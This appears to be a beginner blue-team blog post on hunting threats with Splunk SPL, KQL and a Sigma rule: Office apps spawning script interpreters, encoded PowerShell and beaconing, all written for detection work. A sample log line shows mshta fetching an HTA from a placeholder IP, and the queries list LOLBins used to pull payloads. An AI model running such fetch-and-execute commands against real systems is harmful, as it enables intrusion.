---
title: "TryHackMe — Splunk & SIEM Basics: High-Signal Threat Hunting Queries"
description: "Structuring fast Splunk SPL queries to baseline normal host processes, spot encoded PowerShell, and correlate outbound beaconing."
pubDate: "2024-04-27"
slug: "thm-soc-l1-splunk-basics-and-kql-hunting"
category: "Forensics"
series: "tryhackme"
seriesOrder: 15
difficulty: "Beginner"
tags: ["tryhackme","blue-team","threat-hunting","windows-logs","sigma"]
officialUrl: "https://tryhackme.com/p/LiliaKawaii"
featured: false
comments: true
readingTime: 4
---

Hello everyone — **SuiiKawaii** here! 💙✨ When you first open a SIEM during a TryHackMe SOC L1 room, staring at millions of Windows Event Logs can feel overwhelming. Typing `index=* "powershell"` is the fastest way to hang your browser tab and drown in legitimate admin noise. Today let's look at how to structure crisp, high-signal Splunk SPL (and equivalent KQL) hunting queries that surface attacker behavior in seconds.

![Suisei Intro](/assets/images/advice/book.gif)

---

## Scoping Fast Before You Hunt

Every Splunk search pays an I/O cost across disk buckets before filtering fields. Always anchor three metadata boundaries before any `eval`, `rex`, or `stats` pipe:
1. **Explicit `index=` and `sourcetype=`** (never `index=*` unless mapping unknown log sources).
2. **Narrow time window** (`earliest=-24h@h latest=now` or the lab's exact incident window).
3. **Indexed field filters early** (`EventCode=1` for Sysmon Process Creation, or `EventCode=4688` for Windows Security process auditing).

When hunting across multi-terabyte datasets, pushing numeric or exact string filters before the first pipe (`|`) lets Splunk's TSIDX index skip 99% of irrelevant events immediately.

---

## Hunting Anomalous Parent-Child Process Chains

Malicious payloads rarely start in a vacuum—they inherit a parent process from phishing attachments, browsers, or living-off-the-land binaries (LOLBins). A classic high-signal hunt checks whether productivity apps (`winword.exe`, `excel.exe`, `outlook.exe`, `acrord32.exe`) spawned scripting engines or system utilities:

```spl
index=botsv3 sourcetype="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
| eval parent=lower(ParentImage), child=lower(Image)
| where match(parent, "\\(winword|excel|powerpnt|outlook|acrord32)\.exe$")
  AND match(child, "\\(cmd|powershell|pwsh|wscript|cscript|mshta|rundll32|certutil)\.exe$")
| stats count earliest(_time) as first_seen values(CommandLine) as cmdlines by host, User, parent, child
| convert ctime(first_seen)
```

Sample output from a lab compromise makes the anomaly jump off the screen:

```text
host          User            parent                         child                        count  cmdlines
WS-FIN-04     CORP\j.tanaka   C:\...\Office16\EXCEL.EXE      C:\...\System32\mshta.exe    1      mshta.exe http://198.51.100.42:8080/update.hta
```

Notice we aggregated by `host, User, parent, child` instead of listing raw events. Aggregation collapses repetitive noisy executions while preserving every distinct `CommandLine`.

---

## Catching Encoded PowerShell and Obfuscation Outliers

Attackers routinely hide stage-one downloaders behind PowerShell's `-EncodedCommand` flag—or abbreviated variants like `-enc`, `-e`, or `-ec`—plus caret (`^`) and backtick (`` ` ``) insertion. Instead of matching only literal `-EncodedCommand`, extract flags and inspect command-line length alongside entropy/character patterns:

```spl
index=windows (sourcetype="WinEventLog:Security" EventCode=4688) OR (sourcetype="*Sysmon*" EventCode=1)
| eval cmd=coalesce(CommandLine, Process_Command_Line), proc=lower(coalesce(Image, New_Process_Name))
| where match(proc, "\\(powershell|pwsh)\.exe$")
| eval cmd_len=len(cmd)
| where match(cmd, "(?i)\s[-/](e|ec|enc|encodedcommand)\s+[A-Za-z0-9+/=]{20,}") OR cmd_len > 450
| rex field=cmd "(?i)\s[-/](?:e|ec|enc|encodedcommand)\s+(?<b64_blob>[A-Za-z0-9+/=]{20,})"
| table _time, host, User, cmd_len, b64_blob, cmd
| sort - cmd_len
```

Once you isolate `b64_blob`, remember Windows PowerShell `-EncodedCommand` expects **UTF-16LE** Base64, so decode it safely in Python or CyberChef (`base64 -d | iconv -f UTF-16LE -t UTF-8`) without executing anything.

---

## Correlating Outbound Beaconing & KQL Equivalents

Endpoint logs explain *what* ran; network/proxy telemetry proves *persistence*. Automated C2 agents check in at regular intervals (for instance every 60 seconds with 10% jitter), whereas human browsing produces bursty, high-variance request gaps. Using `streamstats` in Splunk computes the inter-arrival delta per `(src_ip, dest_ip, dest_port)` tuple, letting low standard deviation (`stdev(delta)`) flag robotic callbacks.

If your SOC runs Microsoft Sentinel / Defender XDR alongside Splunk, translating the same process-tree logic to **KQL** keeps detection engineering portable:

```kql
// KQL: Office/PDF parent spawning script interpreter or LOLBin
DeviceProcessEvents
| where Timestamp > ago(24h)
| where InitiatingProcessFileName in~ ("winword.exe", "excel.exe", "outlook.exe", "acrord32.exe")
| where FileName in~ ("cmd.exe", "powershell.exe", "pwsh.exe", "mshta.exe", "wscript.exe", "certutil.exe")
| summarize Hits = count(), Cmds = make_set(ProcessCommandLine, 5) by DeviceName, AccountName, InitiatingProcessFileName, FileName
| order by Hits asc
```

---

## Turning Proven Hunts into Sigma Detections

A threat hunt shouldn't stay trapped inside one analyst's notepad. Once you verify false positives in your environment (for example, an internal Excel add-in calling `cmd.exe /c` from a signed path), exclude only that exact signed parent/command combination and codify the hunt as a vendor-neutral **Sigma** rule:

```yaml
title: Office Application Spawning Script Interpreter or LOLBin
status: experimental
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith:
      - '\winword.exe'
      - '\excel.exe'
      - '\outlook.exe'
  selection_child:
    Image|endswith:
      - '\powershell.exe'
      - '\mshta.exe'
      - '\wscript.exe'
      - '\certutil.exe'
  condition: selection_parent and selection_child
level: high
```

Compile that Sigma rule to SPL or KQL via `sigma convert`, attach a triage runbook for L1 analysts, and every future hunt builds permanent coverage.

---

## Thanks for reading!

Happy hunting, stay sharp on your baselines — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/advice/cinema.gif)
